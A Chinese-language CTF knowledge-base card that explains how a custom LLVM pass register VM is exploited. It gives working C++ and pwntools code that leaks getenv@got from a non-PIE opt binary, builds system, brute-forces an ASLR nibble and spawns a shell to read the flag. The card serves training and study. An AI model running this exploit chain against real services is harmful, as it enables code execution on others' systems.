---
id: ctf-pwn-llvm-pass-register-vm-got-leak-runc-system
title: LLVM Pass 寄存器 VM 题：save/load 任意读写 + runc 任意调用，非 PIE opt 的 getenv@got 泄漏构造 system 并爆破 ASLR 半字节
type: scenario
domain: ctf
path: ctf/pwn
technique: llvm-pass-register-vm-got-leak-runc
tags:
- ctf
- pwn
- llvm
- pass
- vm
- got
- system
- aslr
- bruteforce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1141
  verified_at: '2026-12-13T09:50:32+08:00'
  notes: 已对照原文逐条核对 8 条 op 语义、非 PIE opt 的 getenv@got 泄漏、sftr/borr/chgr 构造 system 序列与第 4 半字节爆破；exp 与文章一致；与工作流卡互关联但利用链不同
url: /docs/ctf/pwn/ctf-pwn-llvm-pass-register-vm-got-leak-runc-system/
draft: false
kb_aliases:
- LLVM Pass VM 逃逸
- runc 任意调用
- getenv GOT 泄漏
- opt 非 PIE GOT
- VM pass 任意读写
- libc 半字节爆破
---

## 一句话结论

题目 pass 把 IR 解释成一个 8 指令寄存器 VM（`addi/chgr/sftr/borr/movr/save/load/runc`）：只有名为 `c0deVmMain` 的函数会执行 VM，其中 `save/load` 以 `regs[6]` 为基址、`regs[7]=regs[6]+0x1000` 做区间校验，构成任意读写；`runc` 执行 `*(regs[6]+y)(regs[x])`，构成任意函数调用。利用 `opt` 未开 PIE、GOT 地址固定：用 `load` 读 `getenv@got` 得到 libc 地址，再用 `sftr/borr/chgr/addi` 按固定偏移拼出 `system`（低三位固定、第 4 个十六进制位随 ASLR 变化，需远程爆破），把 `"$0"` 和 `system` 指针写进内存后 `runc` 调 `system("$0")` 拿 shell。

## 原理

- **VM 的接入方式**：`runOnFunction` 用 `llvm::Value::getName` + `llvm::operator==` 只处理名为 `c0deVmMain` 的函数，并在其 IR 内识别对特定 mangled 名（`edoc::addi` 等）的调用；exp 用 C++ 同名类方法触发（定位方法见工作流卡）。
- **8 条 op 的逆向语义**（由反编译还原）：
  - `addi(x,y,z)`：`regs[x] = y + z`，`x<=5`；
  - `chgr(x,y)`：`regs[x] += y`，`x<=5`、`-0x1000<y<0x1000`，只允许一次；
  - `sftr(x,dir,z)`：`dir==1` 左移 `z` 位，`dir==0` 右移 `z` 位，`x<=5`、`z<0x40`；
  - `borr(x,y,z)`：`regs[x] = regs[y] | regs[z]`，`x<=5`、`y<=5`、`z<=5`；
  - `movr(x,y)`：`regs[x] = regs[y]`，`x<8`、`y<8`（唯一能写 `regs[6]/regs[7]` 的指令）；
  - `save(x,y)`：`*(y+regs[6]) = regs[x]`，`x<=5`、`y<=0x1000`、`y&7==0`、`regs[6]&0xFFF==0`，并自动置 `regs[7]=regs[6]+0x1000`；
  - `load(x,y)`：`regs[x] = *(y+regs[6])`，校验同上；
  - `runc(x,y)`：`*(y+regs[6])(regs[x])`，校验同上。
- **任意读写/任意调用**：`movr(6, r)` 可把基址设成任意页对齐值（`regs[6]&0xFFF==0` 是硬性要求），`y` 在 0x1000 内且 8 对齐，因此能覆盖 `[base, base+0x1000)` 一整页；`load/save` 读写字，`runc` 直接调用页面内指针——三个原语都在合法校验内，不需要越界。
- **非 PIE 的意义**：`opt-12` 未开 PIE，`getenv@got` 等 GOT 项位于固定地址（本题 0x442ad8），因此 `regs[6]=0x442000` + `load(2,0xad8)` 一次就读到 libc 中 `getenv` 的真实地址。
- **由 getenv 构造 system**：两者在同一 libc 里偏移差固定（本题 `0x...44b70` 与 `0x...50d70`）。先用移位清掉含随机位的低 16 位，再用 `borr`/`chgr`/`addi` 把固定位补回（exp 中 `sftr(2,0,16)` 右移 16、`sftr(2,1,12)` 左移 12 归位、`borr 0x400`、`chgr 0xc00`、再 `sftr(2,1,4)` 移位归位），最后 `borr 0xd70` 补上末三位，得到 `system`。
- **为什么要爆破第 4 个半字节**：libc 映射按页对齐，低 12 位（末三位十六进制）在同版本 libc 中固定，但第 13–16 位（第 4 个半字节）随 ASLR 随机；构造时把该位固定成常见值，远程每次连接进程重启都会重新随机，约 1/16 概率命中——重复连接 30+ 次即可拿到 shell。
- **为什么能过校验**：`regs[6]` 取 0x442000、`regs[7]=0x443000`、`y` 取 0xad8/0xb00/0x1000（均 8 对齐且在 0x1000 内），所有 op 参数都在 pass 的校验范围内，VM 会老老实实执行。

## 触发条件

- 题目 pass 只对特定入口函数名与 op mangled 名生效（本题 `c0deVmMain`、`edoc::addi` 等），需先逆向确认。
- `opt` 未开 PIE、GOT 可定位（否则需另寻泄漏）；给定与远程一致的 `libc.so.6` 用于核对偏移。
- 远程服务每次连接重启 `opt`（ASLR 重新随机），且提交格式为 base64(`.ll`)+`EOF`。
- VM 的 `chgr` 只允许使用一次，exp 必须只用一次加法完成必要的进位。

## 利用步骤

1. 按通用流程定位标识符、`runOnFunction` 与全部 op 的 mangled 名，用 C++ 定义 `edoc` 类与 `c0deVmMain`。
2. 设基址：`addi(0,0x442000,0)` + `movr(6,0)`；`addi(1,0x443000,0)` + `movr(7,1)`。
3. 泄漏：`load(2,0xad8)` 读 `getenv@got`。
4. 构造 `system`：`sftr(2,0,16)`、`sftr(2,1,12)`、`addi(5,0x400,0)`、`borr(2,2,5)`、`chgr(2,0xc00)`、`sftr(2,1,4)`、`addi(4,0xd70,0)`、`borr(2,2,4)`。
5. 写字符串与函数指针：`addi(4,0x3024,0)`（即 `"$0"`）+ `save(4,0x1000)`；`save(2,0xb00)` 保存 `system`。
6. 调用：`runc(1,0xb00)` → `system("$0")`。
7. 远程：base64(`exp.ll`)+换行 `EOF` 发送，`cat flag` 取回显；失败立即重连，爆破第 4 个半字节（约 30+ 次）。

## PoC

```cpp
class edoc {
public:
    void addi(unsigned char x, int y, int z) {}
    void chgr(unsigned char x, int y) {}
    void sftr(unsigned char x, bool y, unsigned char z) {}
    void borr(unsigned char x, unsigned char y, unsigned char z) {}
    void movr(unsigned char x, unsigned char y) {}
    void save(unsigned char x, unsigned int y) {}
    void load(unsigned char x, unsigned int y) {}
    void runc(unsigned char x, unsigned int y) {}
};

edoc obj;

int c0deVmMain() {
    obj.addi(0, 0x442000, 0);
    obj.movr(6, 0);                 // regs[6] = 基址
    obj.addi(1, 0x443000, 0);
    obj.movr(7, 1);                 // regs[7] = regs[6] + 0x1000
    obj.load(2, 0xad8);             // regs[2] = getenv@got

    obj.sftr(2, 0, 16);
    obj.sftr(2, 1, 12);
    obj.addi(5, 0x400, 0);
    obj.borr(2, 2, 5);
    obj.chgr(2, 0xc00);
    obj.sftr(2, 1, 4);              // 修正第 4 个半字节到 system 所在段
    obj.addi(4, 0xd70, 0);
    obj.borr(2, 2, 4);              // regs[2] = system

    obj.addi(4, 0x3024, 0);         // "$0"
    obj.save(4, 0x1000);
    obj.save(2, 0xb00);             // 保存 system 指针
    obj.runc(1, 0xb00);             // system("$0")
    return 0;
}
```

```python
from pwn import *
import base64

payload = base64.b64encode(open("exp.ll", "rb").read()) + b"\nEOF\n"
while True:
    try:
        r = remote("target", 0)          # 占位：按题目地址替换
        r.recvuntil(b"(EOF to stop):\n")
        r.send(payload)
        r.sendline("cat flag")
        out = b"".join(r.recvline() for _ in range(4))
        if b"flag" in out:
            print(out); break
        r.close()
    except EOFError:
        continue
```

## 变体与关联

- [[ctf-pwn-llvm-pass-satool-heap-list-stealkey-leak-fakekey-onegadget]]：pass 暴露堆链表操作（`save/takeaway/stealkey/fakekey/run`），用 tcache 耗尽拿 libc 地址后改 one_gadget；本卡是寄存器 VM 的任意读写/任意调用原语，利用路径不同。
- [[ctf-pwn-llvm-pass-signed-char-weaponlist-negative-index-pointer-overwrite]]：利用下标的 `char` 回绕写 BSS 指针；本卡不靠越界，全靠 VM 合法 op 的地址范围设计缺陷。
- [[ctf-pwn-llvm-pass-cpp-exp-workflow]]：本题的入口/op 名定位与 C++ exp 写法见该卡。
- 变体：VM 基址可能用其它寄存器、`save/load` 范围可能更大或更小；若 `opt` 开了 PIE/Full RELRO，需要先找别的泄漏源（如栈/堆地址、`environ`）再换算 libc。

## 检测与防御

- 出题视角：VM 把 `regs[6]` 直接当内存基址并允许 `movr` 任意写寄存器，等价于给了选手任意读写/任意调用原语；设计时应固定基址指向隔离缓冲、限制 `y` 为受限数据集，并避免把 GOT/libc 地址暴露在可读范围。
- 解题视角：先确认 `opt` 的 PIE/RELRO 与 libc 版本；半字节爆破时注意失败要快速重连，避免超时。
